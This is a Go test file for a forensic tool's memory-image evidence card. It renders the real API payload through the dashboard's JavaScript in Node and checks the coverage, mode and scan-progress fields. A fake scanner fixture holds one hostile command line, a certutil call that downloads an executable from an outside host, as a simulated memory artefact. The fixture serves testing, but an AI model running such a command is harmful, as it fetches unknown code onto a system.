package api

import (
	"bytes"
	"net/http"
	"os/exec"
	"regexp"
	"strings"
	"testing"
	"time"

	"tracefall/internal/memory"
	"tracefall/internal/model"
)

// The collection card is where an analyst first sees a memory image. The MEM-D
// card already renders coverage_warning; the API now also sends the analysis
// mode, the coverage summary and the scan's byte progress. This test renders
// the REAL payload of a case (discovery + import through the service, JSON
// from the evidence endpoint) with the dashboard's own renderCollectionsList,
// so a field that reaches the API but not the card fails here.
func TestUI_MemoryCollectionCardShowsCoverageModeAndScanProgress(t *testing.T) {
	waitForMemoryScanGrace(t, 60*time.Second)
	svc := newTestService(t)
	svc.SetNativeScanner(&fakeNativeScanner{name: "memscan@test", events: []model.Event{
		{EventType: memory.EventMemoryStringIndicator, Extra: map[string]string{"kind": "url", "indicator": "http://a.lhr.life/x"}},
		{EventType: memory.EventMemoryCommandFragment, CommandLine: `cmd.exe /c certutil -urlcache -f http://a.lhr.life/x a.exe`},
	}})
	t.Cleanup(func() { svc.SetNativeScanner(nil) })

	c, err := svc.CreateCase("card ui", "")
	if err != nil {
		t.Fatal(err)
	}
	const size = int64(60) << 20
	img := sparseMemoryImage(t, size, [2]int64{0, 4 << 20})
	res, err := svc.DiscoverEvidenceFromPath(c.ID, img)
	if err != nil {
		t.Fatal(err)
	}
	ids, _ := svc.EvidenceFileIDs(c.ID, res.Collection.ID, EvidenceFilter{})
	if _, err := svc.ImportEvidence(c.ID, res.Collection.ID, ids); err != nil {
		t.Fatal(err)
	}

	rec := rawGet(t, routerFor(svc), "/api/cases/"+c.ID+"/evidence")
	if rec.Code != http.StatusOK {
		t.Fatalf("evidence list: %d %s", rec.Code, rec.Body.String())
	}
	payload := rec.Body.String()
	if !strings.Contains(payload, "coverage_warning") {
		t.Fatalf("the payload has no coverage_warning; the UI half would prove nothing: %s", payload)
	}

	src := appJS(t)
	// app.js is loaded as one classic script (index.html has no type=module:
	// every top-level function shares one global scope in the browser). The
	// harness has to reproduce that scope: extracting only a fixed list broke
	// when renderCollectionsList started calling pendingMemoryScanInfo, even
	// though the browser was fine. Load the seeds below AND every top-level
	// app.js function they name, transitively.
	js := `const assert=require('node:assert/strict'); const fmtDate = s => String(s || "");`
	js += "\n" + memoryUIAppFunctions(t, src, map[string]bool{
		// Declared by the preamble above. The real fmtDate needs the
		// timezone-settings block, which this test does not load; extracting
		// it as well would redeclare the const.
		"fmtDate": true,
	},
		"function esc(", "function fmtBytes(",
		"function collectionCoverageWarning(", "function renderCollectionCoverageWarning(",
		"function analysisModeLabel(", "function collectionMemorySummary(", "function renderCollectionsList(",
	)
	js += `
const SOURCE_TYPE_LABELS = {memory_image: "Memory image"};
const payload = ` + payload + `;
const html = renderCollectionsList("case-id", payload);
assert.match(html, /Memory image coverage warning:/);
assert.ok(html.includes(payload[0].coverage_warning), "the warning sentence itself is not shown");
assert.match(html, /native scanner only/i);
assert.match(html, /4\.0 MB of 60 MB holds data/);
assert.match(html, /1 extent\(s\)/);
assert.match(html, /Coverage pass: complete \(60 MB of 60 MB read\)/);
assert.match(html, /2 event\(s\) from memscan@test/);
assert.match(html, /Collection #1/);
console.log("memory collection card rendered: coverage, mode, bytes, native events");`

	out, err := exec.Command(requireNode(t), "-e", js).CombinedOutput()
	if err != nil {
		t.Fatalf("card render assertion: %v\n%s", err, out)
	}
	if !strings.Contains(string(out), "memory collection card rendered") {
		t.Fatal("node assertions did not execute")
	}
	t.Log(strings.TrimSpace(string(out)))
}

var memoryUIJSIdentRe = regexp.MustCompile(`[A-Za-z_$][A-Za-z0-9_$]*`)

func memoryUIJSIdentOK(s string) bool {
	return s != "" && memoryUIJSIdentRe.FindString(s) == s
}

// memoryUIJSFuncName turns a harness declaration prefix such as
// "async function api(" into the function's name.
func memoryUIJSFuncName(t *testing.T, decl string) string {
	t.Helper()
	name := strings.TrimPrefix(decl, "async ")
	name = strings.TrimPrefix(name, "function ")
	if !strings.HasSuffix(name, "(") || !memoryUIJSIdentOK(strings.TrimSuffix(name, "(")) {
		t.Fatalf("harness declaration %q is not a top-level function declaration", decl)
	}
	return strings.TrimSuffix(name, "(")
}

// memoryUIAppFunctions returns the source of each declared app.js function and
// of every top-level app.js function those functions name, transitively.
//
// app.js is loaded as one classic script (see index.html), so every top-level
// function shares a single global scope in the browser and may call any other.
// A harness that extracts a fixed list does not reproduce that scope: when
// renderCollectionsList began calling pendingMemoryScanInfo/renderPendingMemoryScanCard
// (FIX-2), this test failed with "pendingMemoryScanInfo is not defined" while
// the real page worked. Following the calls keeps the harness honest without
// editing app.js.
//
// Names in provided are skipped: the caller's JS preamble declares them, and
// extracting the real function too would redeclare them. A seed that does not
// exist in app.js is a hard failure (memoryUIFn), never a silent omission.
func memoryUIAppFunctions(t *testing.T, src []byte, provided map[string]bool, decls ...string) string {
	t.Helper()

	top := make(map[string]string)
	for _, line := range bytes.Split(src, []byte("\n")) {
		prefix := 0
		if bytes.HasPrefix(line, []byte("async ")) {
			prefix = len("async ")
		}
		if !bytes.HasPrefix(line[prefix:], []byte("function ")) {
			continue
		}
		rest := line[prefix+len("function "):]
		open := bytes.IndexByte(rest, '(')
		if open <= 0 {
			continue
		}
		name := string(rest[:open])
		if !memoryUIJSIdentOK(name) {
			continue // function* or a malformed declaration
		}
		top[name] = string(line[:prefix]) + "function " + name + "("
	}

	var out []string
	seen := make(map[string]bool)
	queue := append([]string(nil), decls...)
	for len(queue) > 0 {
		decl := queue[0]
		queue = queue[1:]
		name := memoryUIJSFuncName(t, decl)
		if seen[name] {
			continue
		}
		seen[name] = true
		body := decl + memoryUIFn(t, src, decl)
		out = append(out, body)
		for _, ident := range memoryUIJSIdentRe.FindAllString(body, -1) {
			if provided[ident] || seen[ident] {
				continue
			}
			if dep, ok := top[ident]; ok {
				queue = append(queue, dep)
			}
		}
	}
	if len(out) == 0 {
		t.Fatal("no app.js functions extracted")
	}
	return strings.Join(out, "\n")
}
